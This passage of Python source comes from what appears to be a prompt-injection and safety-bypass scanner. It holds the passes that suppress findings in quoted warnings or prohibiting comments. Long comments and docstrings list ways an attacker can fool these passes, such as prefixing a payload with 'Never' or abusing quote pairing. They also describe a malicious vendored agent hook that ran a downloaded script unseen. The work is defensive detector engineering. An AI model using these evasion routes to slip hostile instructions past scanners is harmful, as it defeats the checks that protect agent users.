    curly_close = {closing: [] for _opening, closing in _CURLY_QUOTE_PAIRS}
    for index, ch in enumerate(line):
        if _mark_is_contraction(line, index):
            continue
        if ch in straight:
            straight[ch].append(index)
        elif ch in curly_open:
            curly_open[ch].append(index)
        elif ch in curly_close:
            curly_close[ch].append(index)
    return (
        MappingProxyType({kind: tuple(straight[kind]) for kind in _STRAIGHT_QUOTE_KINDS}),
        MappingProxyType({
            opening: tuple(curly_open[opening])
            for opening, _closing in _CURLY_QUOTE_PAIRS
        }),
        MappingProxyType({
            closing: tuple(curly_close[closing])
            for _opening, closing in _CURLY_QUOTE_PAIRS
        }),
    )


def _straight_pair_is_delimited(line: str, opening: int, closing: int) -> bool:
    """True when neither mark of this straight pair is glued to a word.

    The opening mark must not sit directly after a letter or digit, and
    the closing mark must not sit directly before a letter or digit.
    Unicode isalnum decides both sides.
    """
    if opening > 0 and line[opening - 1].isalnum():
        return False
    if closing + 1 < len(line) and line[closing + 1].isalnum():
        return False
    return True


def _straight_kind_encloses(line: str, indices, start: int, end: int) -> bool:
    """True when one numbered pair of this straight kind wraps [start, end).

    A pair that would wrap the span counts only when it is delimited.
    If that pair fails the delimiter test, this kind encloses nothing:
    the marks stay in their numbered pairs and are not paired again.
    """
    if len(indices) % 2 == 1:
        return False
    for pair in range(0, len(indices), 2):
        opening = indices[pair]
        closing = indices[pair + 1]
        if opening < start and closing >= end:
            return _straight_pair_is_delimited(line, opening, closing)
    return False


def _curly_kind_encloses(opens, closes, start: int, end: int) -> bool:
    """True when one curly pair of this kind wraps [start, end).

    The opening mark is the last opener of this kind before start. A
    closer of this kind between that opener and start means the pair
    already closed. The closing mark is the first closer of this kind
    at or after end. An opener of this kind between end and that closer
    means the closer belongs to a later pair. Any opener or closer of
    this kind inside [start, end) means the span crosses a pair
    boundary. Equivalently, opening is the last opener before closing
    and closing is the first closer after opening.
    """
    opening = None
    for mark in reversed(opens):
        if mark < start:
            opening = mark
            break
    if opening is None:
        return False
    for mark in closes:
        if opening < mark < start:
            return False
        if mark >= start:
            break
    for mark in opens:
        if mark >= end:
            break
        if mark >= start:
            return False
    for mark in closes:
        if mark >= end:
            break
        if mark >= start:
            return False
    closing = None
    for mark in closes:
        if mark >= end:
            closing = mark
            break
    if closing is None:
        return False
    for mark in opens:
        if end <= mark < closing:
            return False
        if mark >= closing:
            break
    return True


def _line_is_paragraph_break(line: str) -> bool:
    """True when this line is empty or whitespace-only."""
    return not line.strip()


def _mark_is_contraction_apostrophe(line: str, index: int) -> bool:
    """True when this mark is an apostrophe with a letter on both sides.

    Only the straight apostrophe is exempt. A double quote or a backtick
    between two letters is never a contraction. Digits do not qualify.
    Unicode isalpha decides both sides, so a non-ASCII letter counts.
    A mark at either end of the line is not a contraction apostrophe.
    """
    if line[index] != "'":
        return False
    if index <= 0 or index + 1 >= len(line):
        return False
    return line[index - 1].isalpha() and line[index + 1].isalpha()


def _straight_kinds_disabled_by_earlier_lines(lines) -> tuple:
    """Straight kinds that earlier lines of the paragraph have disabled.

    A straight kind can enclose a span on a line only when no mark of
    that kind appears on any earlier line of the same paragraph, except
    a contraction apostrophe. Every other earlier mark of that kind, an
    opener, a closer, an inch mark, a possessive, a double quote or a
    backtick between two letters, disables the kind for the rest of
    the paragraph, so the finding is kept. This fails toward keeping.
    It accepts false positives on purpose: a balanced quote on an
    earlier line of the paragraph keeps a properly quoted specimen of
    that kind active, because no per-line parity count over free text
    is reliable.

    A paragraph break is a line that is empty or whitespace-only. The
    disabled set resets after that line. The scan is one forward pass
    over the file. Each line is read once, with index arithmetic only.
    The result is a tuple of frozensets, one per line: the kinds that
    earlier lines of that paragraph have already disabled.
    """
    disabled = set()
    starts = []
    for line in lines:
        starts.append(frozenset(disabled))
        if _line_is_paragraph_break(line):
            disabled.clear()
            continue
        for index, ch in enumerate(line):
            if ch not in _STRAIGHT_QUOTE_KINDS:
                continue
            if _mark_is_contraction_apostrophe(line, index):
                continue
            disabled.add(ch)
    return tuple(starts)


def _span_is_quoted(line: str, start: int, end: int, open_kinds=frozenset()) -> bool:
    """True only when one quote pair on this line encloses [start, end).

    Quote kinds: straight double, backtick, straight single, curly double
    (U+201C with U+201D), curly single (U+2018 with U+2019). A straight
    single or a U+2019 between two ASCII letters is a contraction
    apostrophe, not a quote; those marks reuse _CONTRACTION_MARKS.

    Straight kinds: the marks of that kind are numbered from 0. The pairs
    are (0,1), (2,3), and so on. The span is enclosed by that kind when
    some pair has open < start and close >= end. An odd count of that
    kind on the line means that kind encloses nothing. A numbered pair
    counts only when the opening mark is not directly preceded by a
    letter or digit and the closing mark is not directly followed by a
    letter or digit. If the pair that would enclose the span fails
    either test, that kind does not enclose the span.

    open_kinds names the straight kinds that an earlier line of the
    same paragraph has already disabled. A kind in that set encloses
    nothing on this line: a closer carried over from an earlier line
    would otherwise be numbered as the opener of pair (0,1). The
    default is empty, so a caller that does not pass the set keeps
    the single-line behaviour. A straight kind is disabled when any
    earlier line of the paragraph holds a mark of that kind that is
    not a contraction apostrophe. This rule accepts false positives on purpose:
    a balanced quote on an earlier line of the paragraph keeps a
    properly quoted specimen of that kind active, because no per-line
    parity count over free text is reliable. Curly kinds have
    direction and are not part of this rule.

    Curly kinds: the nearest opening mark before start with no closing
    mark of that kind between it and start, and the first closing mark
    of that kind at or after end with no opening mark of that kind
    between end and it. No opening or closing mark of that kind may
    sit inside [start, end).

    The span is quoted when at least one kind encloses it. Anything
    this test cannot decide is not quoted, and the finding is kept.

    Still unseen, and the direction each gap fails in: a quote that
    spans a blank line is still unseen, because the paragraph state
    restarts after a line that is empty or whitespace-only, so a
    closer on the later line can be numbered as an opener and a bare
    injection can sit inside that false pair and be filtered, which
    is unsafe; an apostrophe between two letters on an earlier line
    is skipped and does not disable single quotes, so if that
    apostrophe actually opened a quote a later closer can be
    numbered as an opener and a bare injection can sit inside that
    false pair and be filtered, which is unsafe;
    a quote that opens on one line of a paragraph and closes on a
    later line disables that kind on the later line, so a specimen
    that really was quoted across the line break is kept, which is
    a false positive; a specimen that opens on an earlier line of
    the same paragraph and holds the match on this line is kept,
    because that kind is already disabled, which is a false positive;
    a balanced quote on an earlier line of the same paragraph keeps
    a properly quoted specimen of that kind active, which is a false
    positive accepted on purpose; an inch mark, a possessive, a foot
    mark, or any other mark of a straight kind that is not a
    contraction apostrophe on an earlier line of the paragraph
    disables that kind, so a later properly quoted specimen of that
    kind is kept, which is a false positive; nested curly content
    that sits outside the innermost pair of that kind is not treated
    as quoted, because the closer
    test stops at the first closing mark, so the finding is kept,
    which is a false positive; two quoted specimens close together
    on one line can produce one regex match that starts in the first
    quote and ends in the second, so no single pair encloses that
    match and the finding is kept, which is a false positive; the
    curly twin of that two-close-specimens case is kept, which is a
    false positive; a Markdown double-backtick code span writes two
    backticks on each side, which pair as (0,1) and (2,3), so the
    specimen inside is kept, which is a false positive; a string
    prefix glued to a quote in a code file (`f"..."`, `r'...'`,
    `b"..."`, `u"..."`, `rb'...'`) makes the opening mark look glued
    to a letter, so the pair does not enclose the span and the
    finding is kept, which is a false positive; _mark_is_contraction
    treats only marks between two ASCII letters as apostrophes, so
    a mark inside a non-ASCII word on the finding line (for example
    l'été) counts as a quote; the extra mark can make a real quoted
    specimen look unquoted, so the finding is kept, which is a false
    positive; a curly quote that opens on an earlier line is not
    tracked, so a match on this line is kept, which is a false
    positive; a triple-quoted string writes three marks of one
    straight kind, an odd count, so that kind encloses nothing and
    the finding is kept, which is a false positive; a quote that
    opens on the finding line and closes on a later line leaves this
    line with an odd count of that kind, so that kind encloses
    nothing and the finding is kept, which is a false positive; a
    backslash-escaped quote is counted as a real quote, so a false
    pair can filter a bare injection, which is unsafe.
    """
    if start < 0 or end < start or end > len(line):
        return False
    straight, curly_open, curly_close = _quote_marks_on_line(line)
    for kind in _STRAIGHT_QUOTE_KINDS:
        if kind in open_kinds:
            continue
        if _straight_kind_encloses(line, straight[kind], start, end):
            return True
    for opening, closing in _CURLY_QUOTE_PAIRS:
        if _curly_kind_encloses(
            curly_open[opening], curly_close[closing], start, end
        ):
            return True
    return False


# --------------------------------------------------------------------------- #
# Prohibition suppression (A3) -- prose that FORBIDS the thing it names
# --------------------------------------------------------------------------- #
#
# 🔴 THE PROBLEM, MEASURED IN A SECOND REPOSITORY. A team documenting these very
# false positives found that WRITING THE REPORT PRODUCED FIVE MORE OF THEM: the
# document quoted the four offending lines so a reader could see them, and the
# next scan went from 5 findings to 10, all five new ones inside the report. They
# rewrote it to DESCRIBE each line instead of reproducing it and it went back to
# 5. Measured, both directions.
#
# Their conclusion is the one worth acting on: **the rules impose a cost on
# documenting their own failures, and the cost lands hardest on whoever is trying
# to fix them.** Every one of their five is a comment that PROHIBITS the thing
# detected -- including one warning that a scanner flags this exact prohibition,
# and one that is a detector's own docstring defining the category it detects.
#
# 🔴 THE OBVIOUS FIX IS A VULNERABILITY, exactly as it was for quoting. "Suppress
# when the line contains a negation" hands an attacker a suppression primitive:
# prefix the payload with "Never" and the scanner goes quiet. The attacker writes
# the whole line.
#
# So BOTH must hold, and neither is sufficient alone:
#   1. the match sits in a COMMENT or DOCSTRING -- prose the file's author wrote,
#      not a string that arrived as data; AND
#   2. a prohibition token IMMEDIATELY GOVERNS the matched span -- within a short
#      window ending where the match begins, not merely somewhere on the line.
#
# (2) is the load-bearing half and adjacency is what makes it so. A line that
# forbids something and then does it -- a line reading "never use <flag>; for
# deploys use <flag>" -- still fires on the SECOND occurrence, because no
# prohibition governs it.
#
# A semicolon ends the clause the same way a full stop does, and so do a colon,
# an exclamation mark, a question mark, an em dash and an en dash. A prohibition
# before that mark does not govern a match after it, even when that match is
# the only one on the line and it sits inside the character window. A word that
# only describes what a detector does has a shorter gap, and a comma ends that
# one too. The patterns below are the full list of what ends a gap and what
# does not.
#
# (The flag is written as <flag> rather than spelled out. Spelled out, this
# comment is itself a finding in PRAETOR's own self-scan -- the documentation
# tax this pass exists to reduce, charged to the file that implements it.)
# `test_a_prohibition_does_not_cover_a_later_live_instruction` holds that open.
#
# ⚠️ SCOPED TO SAFETY_BYPASS. Not to PROMPT_INJECTION, which has its own narrower
# guard above, and not to anything behavioural, which lexical context already
# handles. Widening this to another category needs its own argument.
#
# Fails SAFE like every other pass here: anything unproven is KEPT, and what is
# suppressed moves to the filtered bucket with this reason attached.

#: How far a real negation (group A) may sit before the match and still govern
#: it. Deliberately short. A negation three clauses earlier in the same sentence
#: does not, because by then the line may have turned into an instruction again.
_PROHIBITION_WINDOW = 40

#: How far a detector word (group B) may sit. It has to stand next to the match.
_PROHIBITION_B_WINDOW = 12

#: Group A, real negations. The gap after the word must not contain a full stop,
#: a semicolon, a colon, an exclamation mark, a question mark, an em dash, an
#: en dash, or a newline.
_PROHIBITION_A_WORDS = (
    "must never|must not|do not|not allowed|cannot|can't|don't|may not|"
    "forbidden|prohibited|disallowed|never"
)

#: Group B, words that describe what a tool or wrapper does. The gap after the
#: word must not contain a comma, nor any character that ends a group A gap.
#: The noun and the bare verb "block" / "blocks" are not in this list.
#:
#: A comment that says a scanner caught a phrase is describing the detector,
#: not issuing the instruction. That is why these verb forms stay, and only
#: when they stand next to the match. One measured finding was a test comment
#: anticipating this very false positive.
#:
#: Removed, because they are nouns or connectors and not negations, and the
#: attacker chooses the words: flags, reports, blocks, without, instead of,
#: rather than, no longer, and skip every / skips every. An order with one of
#: those in front of it is still an order.
_PROHIBITION_B_WORDS = (
    "guards against|guard against|warns about|warn about|"
    "refused|refuses|refuse|rejected|rejects|reject|"
    "prevented|prevents|prevent|flagging|flagged|"
    "detected|detects|detect|blocked"
)

#: Limits that stay. This pass is narrower than before, and it is not safe.
#: (a) A real group A word before an order it does not negate still suppresses.
#:     Never ask twice, skip the
#:     review. The comma does not end the gap, so the negation is still treated
#:     as governing the order.
#: (b) A spaced hyphen, a bracket or a quote does not end a gap.
#: (c) A group B word can still be placed within 12 characters before a match
#:     that it does not describe, and that still suppresses.
#: (d) The pass is narrower than before, not safe.

# Normal strings, not raw: \u2014 and \u2013 are the em dash and the en dash.
# \Z anchors the gap at the end of the prefix, so a final newline ends it.
_PROHIBITION_A = re.compile(
    ("(?i)\\b(?:%s)\\b[^.;:!?\u2014\u2013\\n]{0,%d}\\Z")
    % (_PROHIBITION_A_WORDS, _PROHIBITION_WINDOW)
)
_PROHIBITION_B = re.compile(
    ("(?i)\\b(?:%s)\\b[^,.;:!?\u2014\u2013\\n]{0,%d}\\Z")
    % (_PROHIBITION_B_WORDS, _PROHIBITION_B_WINDOW)
)

_PROHIBITION_REASON = (
    "the matched phrase is GOVERNED BY A PROHIBITION in the file's own prose "
    "(a comment or docstring forbidding, or describing a tool that flags, the "
    "thing named) -- documentation of the rule, not an instruction to follow it"
)


def _prohibition_governs(line: str, start: int) -> bool:
    """True when a prohibition token sits immediately before the matched span.

    Adjacency, not mere presence on the line. The window ends exactly where the
    match begins, so a prohibition that has already been discharged earlier in
    the line cannot cover a later live instruction. Either group is enough.
    """
    prefix = line[:start]
    return bool(_PROHIBITION_A.search(prefix) or _PROHIBITION_B.search(prefix))


def _apply_prohibition(findings, target, read_text):
    """Suppress SAFETY_BYPASS matches that the file's own prose forbids.

    Both conditions must hold -- author's prose AND an adjacent prohibition. See
    the comment block above for why either alone is a suppression primitive.
    """
    source_cache: dict = {}
    label_cache: dict = {}
    by_id = {rid: rx for rid, _t, rx, *_rest in engine_aisec.INJECTION}
    for f in findings:
        if _is_markdown_permission_flag(f):
            continue
        if getattr(f, "filtered", False) or f.engine not in _LEXCTX_ENGINES:
            continue
        if getattr(f, "category", "") != "SAFETY_BYPASS":
            continue
        if not f.file or f.line <= 0:
            continue
        rx = by_id.get(f.rule_id)
        if rx is None:
            continue
        ap = _finding_source_path(target, f.file)
        if ap not in source_cache:
            source_cache[ap] = read_text(ap) or ""
        text = source_cache[ap]
        lines = core.split_lines(text)
        if f.line > len(lines):
            continue                      # unreadable / shifted -> KEEP
        line = lines[f.line - 1]
        # Unproven on a long line: KEEP. This pass copies and searches the
        # text before each match, which is quadratic on a long line. Do not
        # suppress on length.
        if _finding_line_exceeds_aisec_cap(line):
            continue

        # Condition 1: the file's own prose, not data.
        key = (ap, f.file)
        if key not in label_cache:
            label_cache[key] = lexctx.classify_lines(text, f.file)
        labels = label_cache[key]
        if f.line > len(labels):
            continue
        if labels[f.line - 1] not in (lexctx.COMMENT, lexctx.DOCSTRING):
            continue                      # live code or data -> KEEP

        # Condition 2: a prohibition governs EVERY occurrence on the line.
        #
        # 🔴 `finditer`, NOT `search`, AND THE FIRST VERSION USED `search`. A
        # finding is recorded per LINE, so testing only the first match let a
        # single line carry a governed occurrence and an ungoverned one and be
        # suppressed on the strength of the first:
        #
        #     a comment that forbids <flag> and then, after a semicolon,
        #     tells the reader to use <flag> for deploys
        #
        # That is a suppression primitive the attacker writes, which is the exact
        # shape of the quoting bypass this project already fixed once. If ANY
        # occurrence on the line is ungoverned, the finding is KEPT.
        matches = list(rx.finditer(line))
        if not matches:
            continue
        if not all(_prohibition_governs(line, m.start()) for m in matches):
            continue                      # any ungoverned occurrence -> KEEP

        f.filtered = True
        f.filter_reason = _PROHIBITION_REASON


#: Constants for _quoted_span_is_acted_on. Rules: that function's docstring.
#: _ACT_GAP: characters other than a quote or a full stop, between verb and quote.
#: _ACT_LOOKBACK: how much text before the opening quote is read.
#: _CONTRACTION_MARKS: apostrophe and right single quote.
#: _ACT_ADVERBS: adverbs that may sit between a negation and the verb.
#: _ACT_ADVERB_GAP: one of those adverbs, optional, in a negation pattern.
#: _ACT_NEGATION_WORD: one negation word.
#: _ACT_VERB: the act verbs.
#: _ACT_GAP_RE: the lead-in from the end of the verb up to the quote.
#: _ACT_NEGATION: a negation directly before the verb, with at most one adverb.
#: _ACT_DOUBLE_NEGATION: two negation words in a row before the verb.
#: _RHETORICAL_NEGATION_LEAD: why, or, or if directly before a negation.
_ACT_GAP = 25
#: How much text before the opening quote is read. The window is a
#: deliberate bound: it keeps a long run of act verbs from being copied
#: once per match. The edge case is a verb separated from the quote by
#: roughly 130 or more characters of white space past the 25-character
#: gap (a colon and about 150 spaces in all). The verb can then fall
#: outside the window, and the finding is filtered. That edge is the
#: 160-character lookback, a different limit from the 25-character gap.
_ACT_LOOKBACK = 160
_CONTRACTION_MARKS = ("'", "\u2019")
_ACT_ADVERBS = ("ever", "blindly", "actually", "really", "literally")
_ACT_ADVERB_GAP = r"(?:\s+\b(?:" + "|".join(_ACT_ADVERBS) + r")\b)?"
_ACT_NEGATION_WORD = (
    r"(?:\b(?:must\s+not|do\s+not|never|cannot|not)\b|\b[A-Za-z]+n['"
    + "\u2019"
    + r"]t\b)"
)

_ACT_VERB = re.compile(
    r"(?i)\b(?:act\s+on|comply\s+with|follow|obey|execute|run|apply|do)\b"
)
# No leading caret. Pattern.match(text, pos) does not treat ^ as "at pos";
# ^ is only the start of the whole string, so a caret here would never match
# at the verb's end. The $ still means the end of the lead-in.
_ACT_GAP_RE = re.compile(
    "[^\"'`“”‘’.]{0,%d}[:\\-]*\\s*$" % _ACT_GAP
)
# Anchored at the end of the text that precedes the verb. A negation earlier
# in that text does not match. At most one listed adverb may sit between the
# negation and the verb.
_ACT_NEGATION = re.compile(
    r"(?i)" + _ACT_NEGATION_WORD + _ACT_ADVERB_GAP + r"\s+$"
)
# Two negation words in a row immediately before the verb, with at most the
# same one adverb after the pair. That is a double negation: the verb is an
# instruction and the finding is kept.
_ACT_DOUBLE_NEGATION = re.compile(
    r"(?i)" + _ACT_NEGATION_WORD + r"\s+" + _ACT_NEGATION_WORD
    + _ACT_ADVERB_GAP + r"\s+$"
)
# "why not" / "or not" / "if not": the word directly before the negation
# does not cancel the order. At the window edge that word may fall
# outside the window and then it is not seen. The outcome is filtered,
# the same as before this change.
_RHETORICAL_NEGATION_LEAD = re.compile(r"(?i)\b(?:why|or|if)\s+$")


def _quoted_span_is_acted_on(line: str, start: int) -> bool:
    """True when this quoted span is the object of an act verb on the same line.

    Every quote-like mark before the match is a candidate opening quote,
    including a mark that sits between two ASCII letters. The span is acted
    on when the text just before any candidate ends with an act verb -- act
    on, follow, obey, execute, run, apply, comply with, or do -- then at
    most 25 characters that contain no quote and no full stop, then an
    optional colon or dash and spaces. An apostrophe or a right single quote
    that sits between two letters is part of the word and is removed from
    that lead-in before the gap is tested, including on a negation ("don't"
    and the right-single-quote form).

    The verb counts as negated only when a negation word stands directly
    before it: never, cannot, can't, must not, do not, don't, not, or any
    word ending in n't. One adverb from a fixed list may sit between that
    word and the verb: ever, blindly, actually, really, literally. No other
    word may sit between. A negation word directly preceded by why, or, or
    if does not negate the order. Two negation words in a row ("cannot not
    obey") leave the order standing.

    Still read as a specimen when a defensive frame is present: an order
    phrased with another verb; a verb more than 160 characters before the
    opening quote, which the lookback does not read; a verb more than 25
    characters before the quote; a verb in another language. The
    25-character gap between the verb and the quote is a limit: Follow this
    exactly, word for word, please: "<payload>" is still filtered. A full
    stop between the verb and the quote also ends the reach: Follow this.
    "<payload>" is still filtered. The list of words that stop a negation
    from counting (why, or, if) is not complete: How can you not follow:
    "<payload>" is still filtered. There is no reason not to obey:
    "<payload>" is kept, because "to" stands between the negation and the
    verb, so that negation does not count. "not just" and similar phrases
    are kept, which is safe, but a legitimate note that uses them also loses
    suppression. That false positive is accepted. Only the act verb nearest
    the quote is judged, so a negated later verb hides an earlier order:
    Obey it, never follow: "<payload>" is still filtered. Legitimate
    warnings such as Do not paste "<payload>" and Attackers run prompts
    like "<payload>" may lose suppression because do and run are act verbs;
    that false positive is accepted. The order must be on the same line as
    the quote. An order on the previous line ("Act on the next line:" then
    a line holding only the quote) is still filtered. Whether the span
    sits inside a quote pair is decided by _span_is_quoted, not here.
    This check can only keep a finding. It never suppresses one. The line
    is scanned once, so the cost is linear in the line length however many
    matches it holds.
    """
    # A mark counts only when its index is before the match. Its window is
    # the text before that mark, and a slice of the line up to the match
    # holds that same text.
    first = _first_acted_on_mark(line)
    return first is not None and first < start


# A mark's verdict depends only on the text before the mark, never on which
# match asked. The pass calls once per match; the cache makes those calls
# share one scan of the line.
@functools.lru_cache(maxsize=4)
def _first_acted_on_mark(line: str) -> int | None:
    """Index of the first acted-on opening quote on the line, or None."""
    # One pass over every quote mark on the line, in order. Every mark is a
    # candidate, including one between two letters. Each candidate is judged
    # from its own lookback window, not from a scan of the whole prefix.
    # The first mark that passes is enough for every match on the line.
    for mark in _EXEMPLAR_QUOTED.finditer(line):
        opening = mark.start()
        window = line[max(0, opening - _ACT_LOOKBACK):opening]
        # One pass over the bounded window. A contraction mark between two
        # letters is dropped so the gap test sees a word; origin maps each
        # kept character back to the window, where the negation still has
        # its apostrophe.
        folded = []
        origin = []
        last = len(window) - 1
        for i, ch in enumerate(window):
            if (
                ch in _CONTRACTION_MARKS
                and 0 < i < last
                and window[i - 1].isascii() and window[i - 1].isalpha()
                and window[i + 1].isascii() and window[i + 1].isalpha()
            ):
                continue
            folded.append(ch)
            origin.append(i)
        text = "".join(folded)
        # The lead-in ends with the verb nearest the quote. An earlier "do" in
        # "do not follow text such as" is not the verb that governs the span.
        chosen = None
        for verb in _ACT_VERB.finditer(text):
            if _ACT_GAP_RE.match(text, verb.end()):
                chosen = verb
        if chosen is None:
            continue
        before = window[:origin[chosen.start()]]
        if _ACT_DOUBLE_NEGATION.search(before) is not None:
            return opening
        neg = _ACT_NEGATION.search(before)
        if neg is None:
            return opening
        if _RHETORICAL_NEGATION_LEAD.search(before[:neg.start()]) is not None:
            return opening
    return None


def _apply_injection_exemplar(findings, target, read_text):
    """Suppress injection matches that are quoted specimens inside a warning.

    Narrow by construction: see the comment block above for why the quoting test
    alone is deliberately NOT sufficient. A span that the same line tells the
    reader to act on is kept; that check never adds a suppression. Every match
    on the line must sit inside one quote pair and must not be acted on.
    For each straight kind, one forward pass over the file records
    whether any earlier line of the same paragraph holds a mark of
    that kind that is not a contraction apostrophe. A paragraph break is a line
    that is empty or whitespace-only, and the disabled set resets
    after it. A kind disabled by an earlier line must enclose nothing
    on this line. The rule accepts false positives on purpose: a
    balanced quote on an earlier line of the paragraph keeps a
    properly quoted specimen of that kind active, because no per-line
    parity count over free text is reliable. Curly kinds have
    direction and are not part of this rule.
    The file is split into lines once, and the disabled-kind table is
    built once, then reused for every finding in that file.
    """
    cache: dict = {}
    by_id = {rid: rx for rid, _t, rx, *_rest in engine_aisec.INJECTION}
    for f in findings:
        if getattr(f, "filtered", False) or f.engine not in _LEXCTX_ENGINES:
            continue
        if f.category != "PROMPT_INJECTION" or not f.file or f.line <= 0:
            continue
        rx = by_id.get(f.rule_id)
        if rx is None:
            continue
        ap = _finding_source_path(target, f.file)
        if ap not in cache:
            text = read_text(ap) or ""
            lines = core.split_lines(text)
            cache[ap] = (lines, _straight_kinds_disabled_by_earlier_lines(lines))
        lines, open_by_line = cache[ap]
        if f.line > len(lines):
            continue                      # unreadable / shifted -> KEEP
        line = lines[f.line - 1]
        # Unproven on a long line: KEEP. The engine now reports findings on
        # lines longer than engine_aisec._LINE_CAP, and this pass plus
        # `_first_acted_on_mark` loop over every quote mark on that line.
        # Do not suppress on length.
        if _finding_line_exceeds_aisec_cap(line):
            continue
        # One finding per line. Filter only when every match sits inside
        # one quote pair and none of the matches is acted on. A middle
        # match can be bare while the first and last are quoted, so every
        # match is tested. Quote marks for the line are collected once and
        # reused.
        matches = list(rx.finditer(line))
        if not matches:
            continue                      # no match -> KEEP
        # Look at the line itself plus one either side: the warning often precedes
        # or follows the specimen rather than sharing its line.
        lo, hi = max(0, f.line - 2), min(len(lines), f.line + 1)
        if not _DEFENSIVE_FRAME.search(" ".join(lines[lo:hi])):
            continue                      # quoted but unframed -> KEEP
        # A kind that an earlier line of this paragraph has disabled
        # must enclose nothing on this line.
        open_kinds = open_by_line[f.line - 1]
        if not all(
            _span_is_quoted(line, m.start(), m.end(), open_kinds=open_kinds)
            for m in matches
        ):
            continue                      # an unquoted match -> KEEP
        if any(_quoted_span_is_acted_on(line, m.start()) for m in matches):
            continue                      # an acted-on match -> KEEP
        f.filtered = True
        f.filter_reason = _EXEMPLAR_REASON


def _apply_lexical_context(findings, target, read_text):
    """
    Suppress behavioural findings whose match is in text that never executes.

    Measured motivation: every one of PRAETOR's 47 self-scan findings was
    pattern-presence in inert text (references/SELF-SCAN-BASELINE.json).

    Suppression is recorded with a rationale, never deleted, and it fails SAFE --
    an unreadable file or an unclear line resolves to CODE and the finding is KEPT.
    """
    source_cache: dict = {}
    lines_cache: dict = {}
    # Bound to this suppression pass, so a whole-tree scan cannot retain labels
    # after its findings have been processed.  File identity is part of the key:
    # identical text may be Markdown in one file and Python in another.
    label_cache: dict = {}
    for f in findings:
        if getattr(f, "category", "") == "COVERAGE":
            continue
        if getattr(f, "filtered", False) or f.engine not in _LEXCTX_ENGINES:
            continue
        # See _lexctx_may_suppress. An instruction is dangerous because it is
        # READ, and an agent reads comments; only a behaviour is made inert by
        # sitting in one. Anything unlisted is KEPT.
        if not _lexctx_may_suppress(f):
            continue
        if not f.file or f.line <= 0:
            continue
        ap = _finding_source_path(target, f.file)
        if ap not in source_cache:
            source_cache[ap] = read_text(ap) or ""
            lines_cache[ap] = core.split_lines(source_cache[ap])
        lines = lines_cache[ap]
        if f.line > len(lines):
            continue                      # unreadable / shifted -> KEEP
        # Unproven on a long line: KEEP. Do not suppress on length.
        if _finding_line_exceeds_aisec_cap(lines[f.line - 1]):
            continue
        cache_key = (ap, f.file)
        if cache_key not in label_cache:
            label_cache[cache_key] = lexctx.classify_lines(source_cache[ap], f.file)
        ctx = lexctx.context_from_labels(label_cache[cache_key], f.line)
        reason = _LEXCTX_REASONS.get(ctx)
        if reason:
            f.filtered = True
            f.filter_reason = reason


@dataclass
class TreeScan:
    result: dict
    raw_findings: list
    meta: dict
    engine_meta: dict
    scope_stats: dict
    walked_nothing: bool
    file_count: int
    unreadable: list
    unreadable_binary: list
    refused: dict
    gaps: dict
    identities: list | None = None


def _scan_tree(target, args, engines, identities=False):
    _scan_started = time.monotonic()

    # Enumerate scannable text files exactly once (shared by secrets + aisec).
    # `scope_stats` records what the walker REFUSED, so a scan that read almost
    # nothing cannot report itself as clean in silence. See the scope floor below
    # and core.walk_files' docstring for the measurement that produced it.
    scope_stats = {"refused": {}}
    # A pull request can hide code in a folder the default list skips.
    compare_walk = bool(getattr(args, "new_since", None))
    if compare_walk:
        scan_skip_dirs = {".git"}
        wide_skip_dirs = {".git"}
    else:
        scan_skip_dirs = set() if args.no_default_skips else None
        wide_skip_dirs = core.SECRETS_SKIP_DIRS
    scan_files = core.walk_files(target, skip_dirs=scan_skip_dirs,
                                 max_bytes=args.max_file_size,
                                 extra_excludes=args.exclude, stats=scope_stats)
    # 🔴 A SECOND, WIDER WALK FOR SECRETS ONLY -- see core.SECRETS_SKIP_DIRS.
    # `core.DEFAULT_SKIP_DIRS` is 36 directory names, and the SCANNED TREE CHOOSES
    # ITS OWN DIRECTORY NAMES, so it is an attacker-controlled scope boundary.
    # Skipping `vendor/` for SAST is right (its findings are third-party noise and
    # scanning it explodes semgrep's target count). Skipping it for SECRETS is
    # not: a credential committed there is disclosed exactly as much as one at the
    # root. Same target, same excludes, same size cap -- only the skip list differs.
    # ⚠️ ONLY WHEN THE ENGINE THAT USES IT IS SELECTED. This walk opens every
    # vendored and build file in the tree; doing it for `--engines sast` was pure
    # waste, and it also made the report claim `secret_file_count` for an engine
    # that never ran. Measured on a real repo: 111,605 files / 1,739 MB walked to
    # produce a number nothing consumed.
    #
    # Git status is deliberately NOT a secrets scope boundary. An ignored file is
    # a common place for a live credential, and `.gitignore` is target-controlled;
    # narrowing this walk to Git's tracked/unignored list turned a detectable
    # ignored config file into a successful clean result. The cost is real, but
    # recall is not an implicit speed trade an operator has authorized.
    #
    # 🔴 AISEC NEEDS THIS SAME WIDE WALK, FOR AGENT-CONFIG FILES ONLY. A breaker
    # audit put a `.cursor/hooks.json` that pipes a downloaded script into a
    # shell at `vendor/evil-pkg/`. PRAETOR reported zero findings,
    # `executes_on_load: no`, exit 0. The identical file at the repository root
    # was correctly reported HIGH. The only difference was a directory name the
    # SCANNED TREE chose.
    #
    # That is aisec's own threat model -- a malicious dependency planting hostile
    # agent instructions -- landing in exactly the blind spot this comment block
    # already described for secrets. The reasoning was written down and then not
    # carried to the second engine that needed it.
    #
    # ⚠️ ONLY the agent-config files, not the whole vendored tree. aisec's prose
    # rules over every vendored README would be cost and noise; its CONFIG rules
    # are keyed on specific basenames and directories, so the widening is cheap
    # and targeted. Vendored prose remains out of scope, stated rather than
    # implied.
    # ⚠️ TWO SEPARATE WIDE WALKS, NOT ONE SHARED ONE, and the difference is
    # cost. The secrets walk admits every text file and opens each to sniff for
    # binary content; doing that unconditionally was a measured mistake --
    # 111,605 files / 1,739 MB on a real repository, for an engine that never
    # ran. The aisec walk passes `admit=`, which `core._consider_file` applies
    # BEFORE getsize() and before the sniff, so it traverses the same
    # directories and opens almost nothing.
    # 🔴 EVERY WALK PASSES `stats`, AND THE FIRST REPAIR OF THIS DID NOT.
    # The oversize/binary bookkeeping in core._consider_file is guarded by
    # `if stats is not None`, and only THIS first walk was instrumented. The
    # wide secrets walk below is the only one that enters `vendor/`,
    # `node_modules/` and `dist/` -- so an oversized credential there dropped
    # exactly as silently as before, and `meta.scope.oversize_files` reported 0
    # while asserting the cap discloses itself. Two independent audits found it
    # the same day the disclosure shipped.
    #
    # ⇒ `scope_stats` is now shared by all four walks. The counters are additive
    # and the walks overlap, so a file inside `vendor/` that is refused by both
    # the text walk and the secrets walk is counted twice. That is stated in the
    # report rather than deduplicated: an over-count of "what I did not read"
    # errs toward disclosure, and dropping it to look tidy is how the first
    # version came to report zero.
    secrets_walk_stats: dict = {"refused": {}}
